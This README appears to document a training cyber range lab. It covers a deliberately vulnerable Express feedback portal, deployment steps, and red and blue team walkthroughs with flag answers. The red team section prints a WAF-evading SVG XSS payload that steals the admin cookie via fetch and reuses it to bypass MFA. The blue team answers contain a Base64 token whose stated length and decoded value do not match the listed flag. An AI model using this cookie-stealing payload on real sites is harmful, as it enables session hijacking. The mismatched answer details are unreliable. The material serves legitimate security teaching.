# Cyber Range Practical Lab: Scenario 75 (Cookies Reuse & MFA Bypass)

Practical assessment implementation for the Cyber Range Engineering lab scenario. This repository contains the vulnerable Admin Feedback System web application, Proxmox deployment automation, mock telemetry log generation, and automated validation tests.

---

## 1. Overview & Architecture

The lab models an internal corporate Admin Feedback portal with Multi-Factor Authentication (MFA) enforcement flaws, weak WAF regex blacklist filtering, and broken session verification logic.

### Environment Specifications
- **Target Hostname**: `feedback.admin.local`
- **Web Service**: Node.js / Express running on HTTP port `3075`
- **Blue Team SSH Access**: Custom port `2275` (User: `analyst`, Password: `blue_team_rocks`)
- **Telemetry Logs**: Nginx combined format `access.log` and security `error.log` in `/opt/admin/logs/`

---

## 2. Deployment Instructions

### Option A: Automated Proxmox VM Setup (Recommended)
On a clean Debian 12 / Ubuntu 22.04 VM instance in Proxmox:
```bash
git clone https://github.com/your-username/nauli-security-assessment.git /opt/scenario75
cd /opt/scenario75
sudo bash provisioning/setup_vm.sh
```

The script will automatically:
1. Set hostname to `feedback.admin.local`
2. Install Docker, Docker Compose, and dependencies
3. Configure SSH on port `2275` and create the `analyst` user
4. Initialize forensic logs in `/opt/admin/logs`
5. Start the container stack on port `3075`

### Option B: Docker Compose (Local / Dev)
```bash
docker compose -f docker/docker-compose.yml up -d --build
```

### Option C: Manual Node.js Execution
```bash
cd app
npm install
node server.js
```

---

## 3. Red Team Attack Walkthrough

### Phase 1: Reconnaissance
1. **Server Fingerprinting**: Requesting headers reveals `X-Powered-By: Node.js`.
2. **Hidden Routes**: Inspecting `/robots.txt` reveals disallowed endpoints `/api/verify-mfa` and `/dashboard`.
3. **Source Code Hint**: HTML comment on `/` references `robots.txt`.
4. **Cookie Inspection**: Pre-auth cookie `pre_mfa_session=pending_mfa_verification` is issued with `HttpOnly: false`.

### Phase 2: Defense Evasion (WAF & XSS)
1. **Feedback Method**: `/api/feedback` strictly enforces `POST` requests.
2. **WAF Analysis**: Standard `<script>` tags trigger HTTP `403 Forbidden`.
3. **Filter Bypass**: Using HTML5 `<svg onload=...>` bypasses the tag filter.
4. **Obfuscation**: Evading cookie keyword checks using bracket notation:
   ```javascript
   window['docu'+'ment']['coo'+'kie']
   ```
5. **Cookie Exfiltration**: Payload exfiltrates the administrator session via `fetch()`:
   ```html
   <svg onload="fetch('/api/exfiltrate?cookie='+encodeURIComponent(window['docu'+'ment']['coo'+'kie']))">
   ```

### Phase 3: Initial Access & MFA Bypass
1. **Token Identification**: Stolen cookie uses the prefix `adm_sess` (e.g. `adm_sess_9a8b7c6d5e4f3a2b1c`).
2. **MFA Bypass**: Supplying the stolen admin cookie directly to `/dashboard` skips the `/api/verify-mfa` challenge.
3. **Flag Capture**: The dashboard reflects the payload inside `.xss-payload` and reveals the victory flag:
   `SCENARIO75{RED_C00k13_MFA_Byp4ss_0wn3d}`

---

## 4. Blue Team Forensics Walkthrough

### Phase 1: Log Forensics
1. Connect via SSH: `ssh -p 2275 analyst@feedback.admin.local` (Password: `blue_team_rocks`).
2. Review `/opt/admin/logs/access.log` to identify external traffic from attacker IP `10.10.14.50` (User-Agent `Mozilla/5.0`).
3. Locate unauthorized HTTP `200` access to `/dashboard` at timestamp `18:51:55`.
4. Extract the Base64 exfiltration token from the `X-Forwarded-For` header:
   `UEhBTlRPTUdSSUR7QkxVRV9MMGdfSHVudDNyX000c3Qzcn0`

### Phase 2: Threat Hunting
1. Baseline administrative traffic originates from internal IP `192.168.1.100`.
2. Attacker source IP maps to subnet `10.10.14.0/24`.
3. Inspect `/opt/admin/logs/error.log` for the first WAF block for `<script>` at `18:50:15`.
4. Cross-referencing logs confirms attacker IP `10.10.14.50` never touched `/api/verify-mfa` (`No`).

### Phase 3: Incident Response
1. The exfiltrated header uses `Base64` encoding with a length of `44` characters.
2. Error log flags cookie reuse at `18:53:10` with `CRITICAL` severity and message `Authentication bypass anomaly`.
3. Decoding the Base64 string yields the final Blue Team flag:
   `SCENARIO75{BLUE_L0G_HUnt3r_M4st3r}`

---

## 5. Automated Verification Tests

Run the test suite to validate all Red Team and Blue Team flag paths:
```bash
bash test/run_all_tests.sh
```

---

## 6. Repository Structure

```
.
├── README.md
├── app/
│   ├── logger.js
│   ├── package.json
│   ├── server.js
│   ├── waf.js
│   ├── public/
│   │   ├── css/style.css
│   │   └── robots.txt
│   └── views/
│       ├── dashboard.html
│       ├── index.html
│       └── mfa.html
├── docker/
│   ├── Dockerfile
│   └── docker-compose.yml
├── provisioning/
│   ├── cloud-init.yaml
│   ├── deploy.sh
│   ├── setup_ssh.sh
│   └── setup_vm.sh
├── scripts/
│   ├── generate_traffic.py
│   └── inject_mock_logs.py
└── test/
    ├── run_all_tests.sh
    ├── test_blue_team.py
    └── test_red_team.py
```
